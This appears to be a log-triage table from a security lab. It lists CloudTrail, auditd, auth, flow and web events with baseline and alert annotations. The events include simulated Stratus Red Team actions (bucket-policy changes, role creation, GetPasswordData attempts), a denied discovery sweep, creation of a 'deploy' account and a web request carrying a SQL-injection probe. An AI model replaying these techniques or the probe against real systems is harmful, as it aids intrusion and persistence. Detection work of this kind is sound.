| 03:00:47 | aws | cloudtrail | sso:alice | aws:PutBucketTagging | bucketName=stratus-red-team-bdbp-559b7eb4 | rare alert 80202 level 3; never seen in baseline |
| 03:00:47 | aws | cloudtrail | sso:alice | aws:GetBucketPolicy (NoSuchBucketPolicy) | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:47 | aws | cloudtrail | sso:alice | aws:GetBucketAcl | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:47 | aws | cloudtrail | sso:alice | aws:GetBucketCors (NoSuchCORSConfiguration) | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:47 | aws | cloudtrail | sso:alice | aws:GetBucketWebsite (NoSuchWebsiteConfiguration) | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:47 | aws | cloudtrail | sso:alice | aws:GetBucketVersioning | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:47 | aws | cloudtrail | sso:alice | aws:GetAccelerateConfiguration | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:47 | aws | cloudtrail | sso:alice | aws:PutBucketTagging | bucketName=stratus-red-team-bdbp-559b7eb4 | rare alert 80202 level 3; never seen in baseline |
| 03:00:48 | aws | cloudtrail | sso:alice | aws:GetBucketRequestPayment | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:48 | aws | cloudtrail | sso:alice | aws:GetBucketLifecycle (NoSuchLifecycleConfiguration) | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:48 | aws | cloudtrail | sso:alice | aws:GetBucketReplication (ReplicationConfigurationNotFoundError) | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:48 | aws | cloudtrail | sso:alice | aws:GetBucketEncryption | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:48 | aws | cloudtrail | sso:alice | aws:GetBucketObjectLockConfiguration (ObjectLockConfigurationNotFoundError) | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:48 | aws | cloudtrail | sso:alice | aws:GetBucketLogging | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:48 | aws | cloudtrail | sso:alice | aws:GetBucketTagging | bucketName=stratus-red-team-bdbp-559b7eb4 | never seen in baseline |
| 03:00:49 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 03:00:50 | aws | cloudtrail | sso:alice | aws:PutBucketPolicy ×2 | bucketName=stratus-red-team-bdbp-559b7eb4 | rare alert 80202 level 3; never seen in baseline |
| 03:01:17 | lab-data | auditd |  | audit_bpf:? ×3 |  | seen 7x in 4h of baseline |
| 03:01:17 | lab-data | auditd | lab-data/root | exec:systemd-timedated | /usr/lib/systemd/systemd-timedated | seen 1x in 4h of baseline |
| 03:01:22 | lab-app | auditd |  | audit_bpf:? ×3 |  | seen 8x in 4h of baseline |
| 03:01:22 | lab-app | auditd | lab-app/root | exec:systemd-timedated | /usr/lib/systemd/systemd-timedated | seen 1x in 4h of baseline |
| 03:01:25 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:01:43 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeFlowLogs | ec2 | never seen in baseline |
| 03:01:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetCallerIdentity | sts | never seen in baseline |
| 03:01:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:01:45 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetLogEvents | logs | never seen in baseline |
| 03:01:45 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:01:47 | lab-data | auditd |  | audit_bpf:? ×3 |  | seen 7x in 4h of baseline |
| 03:01:52 | lab-app | auditd |  | audit_bpf:? ×3 |  | seen 8x in 4h of baseline |
| 03:02:22 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 03:02:25 | aws | cloudtrail | sso:alice | aws:GetUser (ValidationException) ×2 | iam | never seen in baseline |
| 03:02:29 | aws | cloudtrail | sso:alice | aws:ListAttachedRolePolicies | roleName=stratus-red-team-ec2-get-pwd-e80bcb4b-role | never seen in baseline |
| 03:02:29 | aws | cloudtrail | sso:alice | aws:PutRolePolicy ×2 | roleName=stratus-red-team-ec2-get-pwd-e80bcb4b-role | rare alert 80202 level 3; never seen in baseline |
| 03:02:29 | aws | cloudtrail | sso:alice | aws:CreateRole | roleName=stratus-red-team-ec2-get-pwd-e80bcb4b-role | rare alert 80202 level 3; never seen in baseline |
| 03:02:29 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=stratus-red-team-ec2-get-pwd-e80bcb4b-role | never seen in baseline |
| 03:02:29 | aws | cloudtrail | sso:alice | aws:CreateRole | roleName=stratus-red-team-ec2-get-pwd-e80bcb4b-role | rare alert 80202 level 3; never seen in baseline |
| 03:02:29 | aws | cloudtrail | sso:alice | aws:ListRolePolicies | roleName=stratus-red-team-ec2-get-pwd-e80bcb4b-role | never seen in baseline |
| 03:02:31 | aws | cloudtrail | sso:alice | aws:DescribeAccountAttributes | ec2 | never seen in baseline |
| 03:02:31 | aws | cloudtrail | sso:alice | aws:AssumeRole (AccessDenied) ×3 | sts | never seen in baseline |
| 03:02:38 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:02:39 | aws | cloudtrail | role:stratus-red-team-ec2-get-pwd-e80bcb4b-role | aws:GetPasswordData (Client.UnauthorizedOperation) | instanceId=i-0lep16yk8w6my3dk | never seen in baseline |
| 03:02:39 | aws | cloudtrail | sso:alice | aws:AssumeRole ×2 | sts | never seen in baseline |
| 03:02:40 | aws | cloudtrail | role:stratus-red-team-ec2-get-pwd-e80bcb4b-role | aws:GetPasswordData (Client.UnauthorizedOperation) ×29 | instanceId=i-whvvt1ue65klfrgr | never seen in baseline |
| 03:03:59 | lab-app | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:04:16 | lab-app | cloudtrail | role:lab-server | aws:GetCallerIdentity | sts | never seen in baseline |
| 03:04:16 | lab-app | auditd | lab-app/root | exec:cut ×2 | cut | seen 18x in 4h of baseline |
| 03:04:18 | lab-app | cloudtrail | role:lab-server | aws:ListBuckets (AccessDenied) | s3 | never seen in baseline |
| 03:04:18 | lab-app | auditd | lab-app/root | exec:cut ×2 | cut | seen 18x in 4h of baseline |
| 03:04:19 | lab-app | cloudtrail | role:lab-server | aws:GetAccountSummary (AccessDenied) | iam | never seen in baseline |
| 03:04:20 | lab-app | cloudtrail | role:lab-server | aws:ListRoles (AccessDenied) | iam | never seen in baseline |
| 03:04:21 | lab-app | cloudtrail | role:lab-server | aws:ListUsers (AccessDenied) ×2 | iam | rare alert 80250 level 5; never seen in baseline |
| 03:04:21 | lab-app | auditd | lab-app/root | exec:cut ×2 | cut | seen 18x in 4h of baseline |
| 03:04:22 | lab-app | cloudtrail | role:lab-server | aws:GetAccountAuthorizationDetails (AccessDenied) | iam | never seen in baseline |
| 03:04:23 | lab-app | cloudtrail | role:lab-server | aws:DescribeSnapshots (Client.UnauthorizedOperation) | ec2 | never seen in baseline |
| 03:04:24 | lab-app | cloudtrail | role:lab-server | aws:DescribeTrails (AccessDenied) | cloudtrail | never seen in baseline |
| 03:04:24 | lab-app | auditd | lab-app/root | exec:cut ×2 | cut | seen 18x in 4h of baseline |
| 03:04:25 | lab-app | cloudtrail | role:lab-server | aws:ListDetectors (AccessDenied) | guardduty | never seen in baseline |
| 03:05:14 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:06:02 | lab-app | auditd | lab-app/root | exec:curl ×2 | curl | never seen in baseline |
| 03:06:20 | lab-app | cloudtrail | role:lab-server | aws:DescribeInstances (Client.UnauthorizedOperation) | ec2 | never seen in baseline |
| 03:06:20 | lab-app | cloudtrail | role:lab-server | aws:GetCallerIdentity | sts | never seen in baseline |
| 03:06:25 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:06:25 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:06:29 | lab-app | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:06:35 | aws | cloudtrail | sso:alice | aws:LookupEvents | cloudtrail | never seen in baseline |
| 03:06:38 | lab-app | auth |  | useradd | Dec 17 03:06:38 ip-10-20-10-16 useradd[4331]: new group: name=deploy, GID=1001 | alert 5901 level 8 |
| 03:06:38 | lab-app | auth | lab-app/deploy | pam:other ×2 | Dec 17 03:06:38 ip-10-20-10-16 chpasswd[4344]: pam_unix(chpasswd:chauthtok): password changed for deploy | rare alert 5555 level 3 |
| 03:06:38 | lab-app | auth | lab-app/deploy | useradd ×2 | dstuser=deploy uid=1001 gid=1001 home=/home/deploy shell=/bin/bash, | alert 5902 level 8 |
| 03:06:38 | lab-data | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:06:38 | lab-app | auditd |  | audit_add_group:useradd" |  | never seen in baseline |
| 03:06:38 | lab-app | auditd |  | audit_add_user:useradd" ×2 |  | never seen in baseline |
| 03:06:38 | lab-app | auditd |  | audit_user_chauthtok:chpasswd" |  | never seen in baseline |
| 03:06:43 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeFlowLogs | ec2 | never seen in baseline |
| 03:06:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:06:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetLogEvents | logs | never seen in baseline |
| 03:06:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
| 03:06:44 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetCallerIdentity | sts | never seen in baseline |
| 03:06:45 | aws | cloudtrail | sso:alice | aws:ListCommands | ssm | never seen in baseline |
| 03:06:45 | lab-nat | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:06:51 | lab-nat | vpcflow |  | flow:ACCEPT | 10.20.0.186:80/6 (32866 bytes) | seen 6x in 4h of baseline |
| 03:06:51 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:40232/6 (9709500 bytes) | seen 6x in 4h of baseline |
| 03:06:51 | lab-nat | vpcflow |  | flow:ACCEPT | 10.20.0.186:80/6 (32866 bytes) | seen 6x in 4h of baseline |
| 03:06:51 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:40232/6 (9709500 bytes) | seen 6x in 4h of baseline |
| 03:06:59 | lab-app | auth | lab-app/deploy | pam:other | Dec 17 03:06:59 ip-10-20-10-16 chpasswd[4366]: pam_unix(chpasswd:chauthtok): password changed for deploy | rare alert 5555 level 3 |
| 03:06:59 | lab-app | auditd |  | audit_user_chauthtok:chpasswd" |  | never seen in baseline |
| 03:07:05 | lab-data | auditd | lab-data/root | exec:mkdir | mkdir -p /run/needrestart | never seen in baseline |
| 03:07:05 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:05 | lab-data | auditd | lab-data/root | exec:touch | touch /run/needrestart/unpacked | seen 3x in 4h of baseline |
| 03:07:05 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:05 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:05 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:05 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:05 | lab-data | other |  | dpkg-decoder ×2 | 2026-12-17 03:07:05 install firebird3.0-common-doc:all <none> 3.0.11.33703.ds4-2ubuntu2 | rare alert 2901 level 3 |
| 03:07:05 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:05 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | other |  | dpkg-decoder ×3 | 2026-12-17 03:07:05 install firebird3.0-common:all <none> 3.0.11.33703.ds4-2ubuntu2 | rare alert 2901 level 3 |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:basename ×4 | basename /usr/bin/dpkg-maintscript-helper | seen 2x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:basename ×43 | basename /usr/bin/dpkg-maintscript-helper | seen 2x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:06 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | other |  | dpkg-decoder ×2 | 2026-12-17 03:07:06 install fonts-dejavu-core:all <none> 2.37-8 | rare alert 2901 level 3 |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:07 | lab-data | other |  | dpkg-decoder | 2026-12-17 03:07:06 install libapr1t64:amd64 <none> 1.7.2-3.1ubuntu0.1 | rare alert 2901 level 3 |
| 03:07:07 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:07 | lab-data | other |  | dpkg-decoder ×12 | 2026-12-17 03:07:06 install libaprutil1t64:amd64 <none> 1.6.3-1.1ubuntu7.1 | rare alert 2901 level 3 |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:08 | lab-data | other |  | dpkg-decoder | 2026-12-17 03:07:07 install libwinpr2-2t64:amd64 <none> 2.11.5+dfsg1-1build2 | rare alert 2901 level 3 |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:08 | lab-data | other |  | dpkg-decoder ×7 | 2026-12-17 03:07:07 install libxkbfile1:amd64 <none> 1:1.1.0-1build4 | rare alert 2901 level 3 |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:basename | basename /usr/bin/dpkg-maintscript-helper | seen 2x in 4h of baseline |
| 03:07:08 | lab-data | other |  | dpkg-decoder | 2026-12-17 03:07:07 install libutf8proc3:amd64 <none> 2.9.0-1build1 | rare alert 2901 level 3 |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:basename | basename /usr/bin/dpkg-maintscript-helper | seen 2x in 4h of baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:tar | tar -x -f - --warning=no-timestamp | never seen in baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:rm | rm -rf -- /var/lib/dpkg/tmp.ci | seen 11x in 4h of baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:mkdir | mkdir -p /run/needrestart | never seen in baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:touch | touch /run/needrestart/unpacked | seen 3x in 4h of baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:basename ×2 | basename /usr/bin/dpkg-maintscript-helper | seen 2x in 4h of baseline |
| 03:07:08 | lab-data | auditd | lab-data/root | exec:update-alternatives | update-alternatives --install /etc/mysql/my.cnf my.cnf /etc/mysql/my.cnf.fallback 100 | never seen in baseline |
| 03:07:09 | lab-data | auditd | lab-data/root | exec:basename ×4 | basename /usr/bin/dpkg-maintscript-helper | seen 2x in 4h of baseline |
| 03:07:09 | lab-data | auditd | lab-data/root | exec:mkdir | mkdir /usr/local/share/fonts | never seen in baseline |
| 03:07:09 | lab-data | auditd | lab-data/root | exec:chmod | chmod 2775 /usr/local/share/fonts | seen 8x in 4h of baseline |
| 03:07:09 | lab-data | auditd | lab-data/root | exec:chown | chown root:staff /usr/local/share/fonts | never seen in baseline |
| 03:07:09 | lab-data | auditd | lab-data/root | exec:basename ×43 | basename /usr/bin/dpkg-maintscript-helper | seen 2x in 4h of baseline |
| 03:07:09 | lab-data | auditd | lab-data/root | exec:ldconfig.real | /sbin/ldconfig.real -r / | never seen in baseline |
| 03:07:09 | lab-data | auditd | lab-data/root | exec:setpriv | setpriv --reuid man --regid man --init-groups -- /usr/bin/mandb | never seen in baseline |
| 03:07:09 | lab-data | auditd |  | exec:mandb | /usr/bin/mandb -pq | never seen in baseline |
| 03:07:09 | lab-data | other |  | dpkg-decoder ×75 | 2026-12-17 03:07:08 status half-configured libpixman-1-0:amd64 0.42.2-1build1 | alert 2904 level 7 |
| 03:07:11 | lab-data | auditd | lab-data/root | exec:perl | /usr/bin/perl /usr/sbin/update-catalog --quiet --update-super | never seen in baseline |
| 03:07:11 | lab-data | auditd | lab-data/root | exec:ldconfig.real | /sbin/ldconfig.real -r / | never seen in baseline |
| 03:07:11 | lab-data | other |  | dpkg-decoder ×16 | 2026-12-17 03:07:11 status installed man-db:amd64 2.12.0-4build2 | alert 2902 level 7 |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:test ×2 | /usr/bin/test -e /usr/share/dbus-1/system-services/org.freedesktop.PackageKit.service | seen 4x in 4h of baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:gdbus | /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --timeout | seen 1x in 4h of baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:packagekitd | /usr/libexec/packagekitd | seen 1x in 4h of baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:echo | /bin/echo | seen 1x in 4h of baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:dbus-send | dbus-send --system --dest=org.freedesktop.login1 --print-reply /org/freedesktop/login1 org.freedesktop.DBus.Properties.G | never seen in baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:rm | rm -f /run/needrestart/unpacked | seen 11x in 4h of baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:perl | /usr/bin/perl /usr/sbin/needrestart -m u | never seen in baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:systemd-detect-virt ×2 | /usr/bin/systemd-detect-virt --vm --quiet | seen 1x in 4h of baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:perl ×2 | needrestart | never seen in baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:who | who -r | never seen in baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:perl ×5 | needrestart | never seen in baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:locale | locale charmap | never seen in baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:perl | /usr/bin/perl /usr/sbin/needrestart -m u | never seen in baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:systemd-detect-virt ×2 | /usr/bin/systemd-detect-virt --vm --quiet | seen 1x in 4h of baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:perl ×3 | needrestart | never seen in baseline |
| 03:07:12 | lab-data | auditd | lab-data/root | exec:who | who -r | never seen in baseline |
| 03:07:13 | lab-data | auditd | lab-data/root | exec:touch | touch /var/lib/update-notifier/dpkg-run-stamp | seen 3x in 4h of baseline |
| 03:07:13 | lab-data | auditd | lab-data/root | exec:find | find /var/lib/apt/lists/ /etc/apt/sources.list //var/lib/dpkg/status -type f -newer /var/lib/update-notifier/updates-ava | seen 1x in 4h of baseline |
| 03:07:13 | lab-data | auditd | lab-data/root | exec:dirname | dirname /var/lib/update-notifier/updates-available | seen 2x in 4h of baseline |
| 03:07:13 | lab-data | auditd | lab-data/root | exec:mktemp | mktemp -p /var/lib/update-notifier | seen 12x in 4h of baseline |
| 03:07:14 | lab-data | auditd | lab-data/root | exec:mv | mv /var/lib/update-notifier/tmp.AVhIsTkuQu /var/lib/update-notifier/updates-available | seen 1x in 4h of baseline |
| 03:07:14 | lab-data | auditd | lab-data/root | exec:chmod | chmod +r /var/lib/update-notifier/updates-available | seen 8x in 4h of baseline |
| 03:07:14 | lab-data | auditd | lab-data/root | exec:rm | rm -f /var/lib/update-notifier/tmp.AVhIsTkuQu | seen 11x in 4h of baseline |
| 03:07:38 | lab-nat | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:08:02 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 203.0.113.204:80/6 (32866 bytes) | seen 6x in 4h of baseline |
| 03:08:46 | lab-data | auditd |  | exec:fwupdmgr | /usr/bin/fwupdmgr refresh | seen 3x in 4h of baseline |
| 03:08:46 | lab-data | auditd | lab-data/root | exec:kmod | /sbin/modprobe -abq sd_mod | seen 1x in 4h of baseline |
| 03:08:46 | lab-data | auditd |  | audit_bpf:? |  | seen 7x in 4h of baseline |
| 03:08:46 | lab-data | auditd | lab-data/root | exec:fwupd | /usr/libexec/fwupd/fwupd | seen 1x in 4h of baseline |
| 03:08:47 | lab-data | auditd | lab-data/root | exec:probe-bcache | /usr/lib/udev/probe-bcache -o udev /dev/nvme0n1p14 | seen 1x in 4h of baseline |
| 03:08:59 | lab-app | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:09:21 | lab-app | web |  | http:GET ×5 | /rest/products/search?q=%27 -> 200 | rare alert 31164 level 6; never seen in baseline |
| 03:09:21 | lab-app | zeek_conn |  | conn:http ×3 | 10.20.10.16:3000 sent=105B | never seen in baseline |
| 03:09:22 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
| 03:09:22 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59978/6 (1536 bytes) | never seen in baseline |
| 03:09:22 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (425 bytes) | never seen in baseline |
| 03:09:22 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:59974/6 (634 bytes) | never seen in baseline |
| 03:09:22 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:3000/6 (431 bytes) | never seen in baseline |
